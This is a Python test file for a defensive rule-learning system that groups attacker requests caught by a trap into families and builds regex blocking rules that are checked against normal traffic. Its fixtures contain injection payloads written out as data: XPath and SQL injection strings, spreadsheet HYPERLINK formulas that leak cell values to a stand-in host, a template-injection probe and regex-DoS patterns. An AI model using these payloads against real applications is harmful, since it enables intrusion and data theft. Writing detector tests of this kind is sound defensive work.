"""The Wheel (6b): families, rule building, the safety check, the rule format and the turn."""

import json
import re
import sqlite3
import time
from contextlib import closing
from datetime import datetime, timedelta, timezone

import pytest
from fakeredis import FakeRedis

from brain.eyes import body_parts
from brain.learned import MAX_PATTERN_CHARS, compile_learned
from brain.rules import RULES, match_request, match_rules
from tests.test_wheel import NOW, Db, wheel_settings
from wheel import benign
from wheel.config import WheelSettings
from wheel.confirm import Sample
from wheel.families import cluster, has_payload, inspection_strings
from wheel.manage import main as manage
from wheel.minirules import build_for_family, rule_id
from wheel.rulestore import RuleStore
from wheel.run import run_turn
from wheel.turns import TurnLog

SETTINGS = WheelSettings(benign_size=600)
NORMAL = benign.synthetic(600)


def sample(index: int, path: str = "/rest/products/search", query: str = "", body: str = "", reason: str = "sticky") -> Sample:
    return Sample(index, "t", "s1", "GET", path, query, body, reason, "trap")


def xpath_family(count: int = 5) -> list[Sample]:
    return [sample(i, query=f"q=' or count(/*)={i} or 'a'='a") for i in range(1, count + 1)]


def csv_family(count: int = 5) -> list[Sample]:
    return [sample(50 + i, "/api/Feedbacks", body=json.dumps({"comment": f'=HYPERLINK("http://e.test/{i}"&A1,"c")'}))
            for i in range(count)]


def rule_for(family: list[Sample]):
    outcome = build_for_family(family, NORMAL, SETTINGS)
    assert outcome.rules, outcome.rejected
    return compile_learned("t", outcome.rules[0].pattern)


# --- families ----------------------------------------------------------------------------

def test_variations_of_one_attack_form_one_family_and_different_attacks_do_not_mix():
    families = cluster(xpath_family() + csv_family(), SETTINGS.cluster_distance)
    assert sorted(len(f) for f in families) == [5, 5]
    assert all(len({s.path for s in f}) == 1 for f in families)


def test_clustering_copes_with_one_sample_or_none():
    assert cluster([], 0.7) == []
    assert [len(f) for f in cluster([sample(1, query="q='x")], 0.7)] == [1]


def test_a_request_with_nothing_to_compare_after_cleaning_is_its_own_family():
    empty = [sample(i, "/", body='{"password":"[redacted]"}') for i in range(3)]
    assert sorted(len(f) for f in cluster(empty, 0.7)) in ([1, 1, 1], [3])  # must not crash


def test_scrub_markers_are_not_treated_as_attack_text():
    strings = inspection_strings("/login", "", '{"email":"[email]","password":"[redacted]"}')
    assert strings[0] == "/login" and not any("redacted" in s or "[email]" in s for s in strings)


@pytest.mark.parametrize("path, query, body, expected", [
    ("/api/Users", "", "", False),  # browsing
    ("/rest/products/search", "q=apple", "", True),
    ("/api/Feedbacks", "", '{"a":1}', True),
    ("/x%23%3Cscript%3E", "", "", True),  # the payload is in the path
])
def test_only_requests_with_input_can_carry_a_payload(path, query, body, expected):
    assert has_payload(sample(1, path, query, body)) is expected


# --- building rules ----------------------------------------------------------------------

def test_a_family_gets_a_rule_that_matches_all_its_members_and_new_variations():
    family = xpath_family()
    rule = rule_for(family)
    assert all(rule.pattern.search(" ".join(inspection_strings(m.path, m.query, m.body))) for m in family)
    new_variation = sample(99, query="q=' OR  count( /* ) = 77 or 'z'='z")
    assert match_request(new_variation.path, new_variation.query, [], extra=[rule]) is rule


def test_the_rule_blocks_the_attack_but_not_ordinary_requests():
    rule = rule_for(csv_family())
    hit = json.dumps({"comment": '=HYPERLINK("http://other.test/9"&B2,"x")'})
    assert match_request("/api/Feedbacks", "", body_parts(hit), extra=[rule]) is rule
    ordinary = [("/rest/products/search", "q=apple juice", ""), ("/api/Feedbacks", "", '{"comment":"great, hyperlink to docs"}')]
    assert all(match_request(p, q, body_parts(b), extra=[rule]) is None for p, q, b in ordinary)


def test_a_family_of_browsing_requests_never_becomes_a_rule():
    outcome = build_for_family([sample(i, "/api/Users") for i in range(5)], NORMAL, SETTINGS)
    assert outcome.rules == [] and outcome.rejected == "too-small"


def test_too_few_requests_do_not_make_a_family():
    assert build_for_family(xpath_family(2), NORMAL, SETTINGS).rejected == "too-small"


def test_requests_the_fixed_rules_already_block_teach_nothing():
    union = [sample(i, query=f"q=' UNION SELECT {i} --") for i in range(5)]
    assert build_for_family(union, NORMAL, SETTINGS).rejected == "too-small"


def test_a_family_with_nothing_in_common_gets_no_rule():
    odd = [sample(1, query="q=<<aaa>>"), sample(2, query="q={{{{bbb}}}}"), sample(3, query="q=[[ccc]]"), sample(4, query="q=^^ddd^^")]
    assert build_for_family(odd, NORMAL, SETTINGS).rejected == "no-shared-pattern"


def test_rules_are_stable_and_unique_per_pattern():
    assert rule_for(xpath_family()).id == rule_for(xpath_family()).id
    first = build_for_family(xpath_family(), NORMAL, SETTINGS).rules[0]
    second = build_for_family(csv_family(), NORMAL, SETTINGS).rules[0]
    assert first.id == rule_id(first.pattern) and first.id != second.id


def test_a_family_can_need_more_than_one_rule():
    mixed = xpath_family(5) + [sample(60 + i, query=f"q={{{{ self.__class__.__mro__[{i}] }}}} boom") for i in range(4)]
    rules = build_for_family(mixed, NORMAL, WheelSettings(min_coverage=0.5, benign_size=0)).rules
    assert 1 <= len(rules) <= 3


# --- the safety check: no rule may block normal traffic ----------------------------------

def test_a_rule_that_would_block_normal_traffic_is_rejected():
    """The family's only shared pattern is something normal people type, so there must be no rule."""
    shared = [sample(i, query=f"q=I (really) love juice {i}") for i in range(5)]
    normal = [inspection_strings("/rest/products/search", "q=I (really) love juice", "")]
    outcome = build_for_family(shared, normal, WheelSettings(benign_size=0))
    assert outcome.rules == [] and outcome.rejected == "matches-normal-traffic"


def test_a_rule_specific_enough_to_miss_the_normal_request_is_allowed():
    """The same shared text, but the rule includes a part normal traffic does not have."""
    family = [sample(i, query=f"q=I (really) love juice number {i}!!!") for i in range(5)]
    normal = [inspection_strings("/rest/products/search", "q=I (really) love juice", "")]
    rules = build_for_family(family, normal, WheelSettings(benign_size=0)).rules
    assert rules and not re.compile(rules[0].pattern, re.IGNORECASE).search(normal[0][1])


def test_the_safe_candidate_is_chosen_when_a_better_one_would_block_normal_traffic():
    family = [sample(i, query=f"q=' or count(/*)={i} or 'a'='a") for i in range(1, 6)]
    normal = [inspection_strings("/s", "q=' or count(/*)=0", "")]  # a normal request sharing the best fragment
    outcome = build_for_family(family, normal, WheelSettings(benign_size=0))
    pattern = outcome.rules[0].pattern
    assert not re.compile(pattern, re.IGNORECASE).search(normal[0][1])
    assert all(re.compile(pattern, re.IGNORECASE).search(" ".join(inspection_strings(m.path, m.query, m.body))) for m in family)


def test_real_decoyed_requests_that_were_never_confirmed_count_as_normal_traffic(tmp_path):
    db = Db(tmp_path / "w.db")
    db.signal("attacker", "decoy:trap", "trap-hit")
    for i in range(1, 6):
        db.sample("attacker", "/rest/products/search", f"q=' or count(/*)={i} or 'a'='a")
    for i in range(6):  # an innocent session sent the same shape
        db.sample("someone", "/rest/products/search", f"q=' or count(/*)={i} or 'a'='a", reason="unusual")
    store = RuleStore(FakeRedis())
    summary = run_turn(wheel_settings(db, benign_size=0), NOW, store)
    assert summary["rules_new"] == 0 and summary["rejected"] == {"matches-normal-traffic": 1}


def test_requests_the_models_called_attacks_are_not_counted_as_normal(tmp_path):
    db = Db(tmp_path / "w.db")
    db.signal("attacker", "decoy:trap", "trap-hit")
    for i in range(1, 6):
        db.sample("attacker", "/rest/products/search", f"q=' or count(/*)={i} or 'a'='a")
        db.sample("other", "/rest/products/search", f"q=' or count(/*)={i} or 'a'='a", reason="uncertain-attack")
    summary = run_turn(wheel_settings(db, benign_size=0), NOW, RuleStore(FakeRedis()))
    assert summary["rules_new"] == 1


def test_the_synthetic_corpus_is_reproducible_and_looks_normal():
    assert benign.synthetic(50) == benign.synthetic(50)
    assert benign.synthetic(0) == []
    assert not any(match_rules(*strings) for strings in benign.synthetic(300))  # no fixed rule fires on it either


# --- the rule format: what the Gate will accept ------------------------------------------

@pytest.mark.parametrize("pattern", [
    r"'\s*or\s*count\s*\(\s*/\s*\*",
    r'=\s*hyperlink\s*\(\s*"\s*http\s*:',
    r"<<\s*aaa\s*>>",
    r"foo\s*bar\s*baz",
])
def test_good_patterns_are_accepted(pattern):
    assert compile_learned("f-1", pattern) is not None


@pytest.mark.parametrize("pattern", [
    "(a+)+$", "(a|b)+evil", "[a-z]+evil", ".*evil.*", "ab+cd", "evil{2,9}", "a|b", "^evil", "evil$",
    r"\d+evil", r"\bevil\b", r"(?i)evil", r"\x41\x41\x41\x41", r"(?:evil)", "x" * (MAX_PATTERN_CHARS + 1),
    "", r"\s*", r"\s*\s*\s*", "abc", "a.b.c.d.e", r"evil\s+more", r"a\s*+b\s*cdef",
])
def test_dangerous_or_too_short_patterns_are_refused(pattern):
    assert compile_learned("f-1", pattern) is None


@pytest.mark.parametrize("bad_id", ["", "has space", "x" * 41, "a/b", "a:b", 5, None])
def test_bad_ids_and_non_text_patterns_are_refused(bad_id):
    assert compile_learned(bad_id, "evil text here") is None
    assert compile_learned("f-1", 123) is None and compile_learned("f-1", None) is None


def test_the_rule_gets_the_wheel_prefix_and_ignores_case():
    rule = compile_learned("f-ab12", r"evil\s*payload")
    assert rule.id == "wheel:f-ab12" and rule.pattern.search("an EVIL   Payload here")


def test_every_pattern_the_builder_produces_is_accepted_by_the_gate_format():
    for family in (xpath_family(), csv_family()):
        for found in build_for_family(family, NORMAL, SETTINGS).rules:
            assert compile_learned("x", found.pattern) is not None


def test_a_hostile_pattern_cannot_be_slow():
    """Even a worst-case input against an accepted pattern stays fast: there is no nested quantifier."""
    rule = compile_learned("f-1", r"a\s*a\s*a\s*a\s*a\s*a\s*a\s*a\s*b")
    started = time.perf_counter()
    rule.pattern.search("a" + " " * 20_000 + "a" * 2_000)
    assert time.perf_counter() - started < 1.0


# --- the store ---------------------------------------------------------------------------

def test_the_store_activates_refreshes_lists_and_removes_rules():
    redis = FakeRedis()
    store = RuleStore(redis)
    assert store.activate("f-1", "evil text here", timedelta(hours=2), turn=3) is True
    assert store.activate("f-1", "evil text here", timedelta(hours=5), turn=4) is False  # a refresh, not a new rule
    assert redis.ttl("wheel:rule:f-1") > 2 * 3600
    assert store.active()["f-1"]["pattern"] == "evil text here" and store.active()["f-1"]["turn"] == 4
    assert store.remove("f-1") is True and store.remove("f-1") is False and store.active() == {}


def test_a_rule_that_is_not_relearned_expires():
    redis = FakeRedis()
    RuleStore(redis).activate("f-1", "evil text here", timedelta(seconds=1), turn=1)
    redis.pexpire("wheel:rule:f-1", 1)
    time.sleep(0.05)
    assert RuleStore(redis).active() == {}


def test_the_manage_command_lists_and_removes(monkeypatch, capsys):
    redis = FakeRedis()
    monkeypatch.setattr("wheel.manage.Redis.from_url", lambda *a, **k: redis)
    RuleStore(redis).activate("f-9", "evil text here", timedelta(hours=3), turn=2)
    assert manage(["list"]) == 0 and "f-9" in capsys.readouterr().out
    assert manage(["remove", "f-9"]) == 0 and manage(["remove", "f-9"]) == 1
    assert manage(["list"]) == 0 and "no active rules" in capsys.readouterr().out


# --- a whole turn ------------------------------------------------------------------------

def confirmed_attacker(db: Db, families=(xpath_family, csv_family), session: str = "attacker") -> None:
    db.signal(session, "decoy:trap", "trap-hit")
    for family in families:
        for member in family():
            db.sample(session, member.path, member.query, member.body)


def test_a_turn_learns_a_rule_per_family_and_logs_it(tmp_path):
    db = Db(tmp_path / "w.db")
    confirmed_attacker(db)
    store = RuleStore(FakeRedis())
    summary = run_turn(wheel_settings(db, benign_size=300), NOW, store)
    assert summary["families"] == 2 and summary["rules_new"] == 2 and summary["rejected"] == {}
    assert len(store.active()) == 2
    row = TurnLog(db.path).recent()[0]
    assert row["status"] == "learned" and json.loads(row["summary"])["rules_new"] == 2
    audit = TurnLog(db.path).rules()
    assert {r["rule_id"] for r in audit} == set(store.active())
    assert all(r["covers"] == r["family_size"] == 5 for r in audit)


def test_a_second_turn_refreshes_the_same_rules_instead_of_adding_more(tmp_path):
    db = Db(tmp_path / "w.db")
    confirmed_attacker(db)
    store = RuleStore(FakeRedis())
    run_turn(wheel_settings(db, benign_size=300), NOW, store)
    again = run_turn(wheel_settings(db, benign_size=300), NOW, store)
    assert again["rules_new"] == 0 and again["rules_refreshed"] == 2 and len(store.active()) == 2
    assert len(TurnLog(db.path).rules()) == 2
    assert {r["first_turn"] for r in TurnLog(db.path).rules()} != {r["last_turn"] for r in TurnLog(db.path).rules()}


def test_a_turn_adds_at_most_the_configured_number_of_rules(tmp_path):
    db = Db(tmp_path / "w.db")
    confirmed_attacker(db)
    store = RuleStore(FakeRedis())
    summary = run_turn(wheel_settings(db, benign_size=300, max_new_rules=1), NOW, store)
    assert summary["rules_new"] == 1 and summary["rejected"] == {"turn-limit": 1} and len(store.active()) == 1


def test_nothing_is_learned_without_a_confirmed_session(tmp_path):
    db = Db(tmp_path / "w.db")
    for member in xpath_family():
        db.sample("nobody", member.path, member.query, member.body)
    store = RuleStore(FakeRedis())
    summary = run_turn(wheel_settings(db, benign_size=300), NOW, store)
    assert summary["rules_new"] == 0 and store.active() == {}


def test_a_turn_with_nothing_to_learn_skips_building_the_normal_corpus(tmp_path):
    db = Db(tmp_path / "w.db")
    assert run_turn(wheel_settings(db, benign_size=10**7), NOW, RuleStore(FakeRedis()))["normal_requests"] == 0


def test_rules_expire_after_the_configured_time(tmp_path):
    db = Db(tmp_path / "w.db")
    confirmed_attacker(db, families=(xpath_family,))
    redis = FakeRedis()
    run_turn(wheel_settings(db, benign_size=300, rule_ttl=timedelta(hours=3)), NOW, RuleStore(redis))
    (key,) = redis.keys("wheel:rule:*")
    assert 2 * 3600 < redis.ttl(key) <= 3 * 3600


def test_a_redis_failure_is_a_failed_turn_not_a_silent_one(tmp_path):
    from redis.exceptions import ConnectionError as RedisDown

    class Down(FakeRedis):
        def exists(self, *a, **k):
            raise RedisDown("down")

    db = Db(tmp_path / "w.db")
    confirmed_attacker(db, families=(xpath_family,))
    with pytest.raises(RedisDown):
        run_turn(wheel_settings(db, benign_size=300), NOW, RuleStore(Down()))
    assert TurnLog(db.path).recent()[0]["status"] == "failed"


def test_new_settings_are_read_from_the_environment_and_validated(monkeypatch):
    for name, value in {"WHEEL_CLUSTER_DISTANCE": "0.5", "WHEEL_MIN_FAMILY_SIZE": "4", "WHEEL_MIN_COVERAGE": "0.9",
                        "WHEEL_MAX_RULES_PER_FAMILY": "2", "WHEEL_MAX_NEW_RULES": "7", "WHEEL_RULE_TTL_HOURS": "12",
                        "WHEEL_BENIGN_SIZE": "100", "REDIS_URL": "redis://example.test:6379/1"}.items():
        monkeypatch.setenv(name, value)
    loaded = WheelSettings.from_env()
    assert (loaded.cluster_distance, loaded.min_family_size, loaded.min_coverage) == (0.5, 4, 0.9)
    assert (loaded.max_rules_per_family, loaded.max_new_rules, loaded.rule_ttl) == (2, 7, timedelta(hours=12))
    assert (loaded.benign_size, loaded.redis_url) == (100, "redis://example.test:6379/1")
    for bad in ({"min_family_size": 1}, {"max_rules_per_family": 0}, {"max_new_rules": 0}, {"cluster_distance": 1},
                {"cluster_distance": 0}, {"min_coverage": 0.4}, {"min_coverage": 1.1}, {"rule_ttl": timedelta(0)},
                {"benign_size": -1}):
        with pytest.raises(ValueError):
            WheelSettings(**bad)
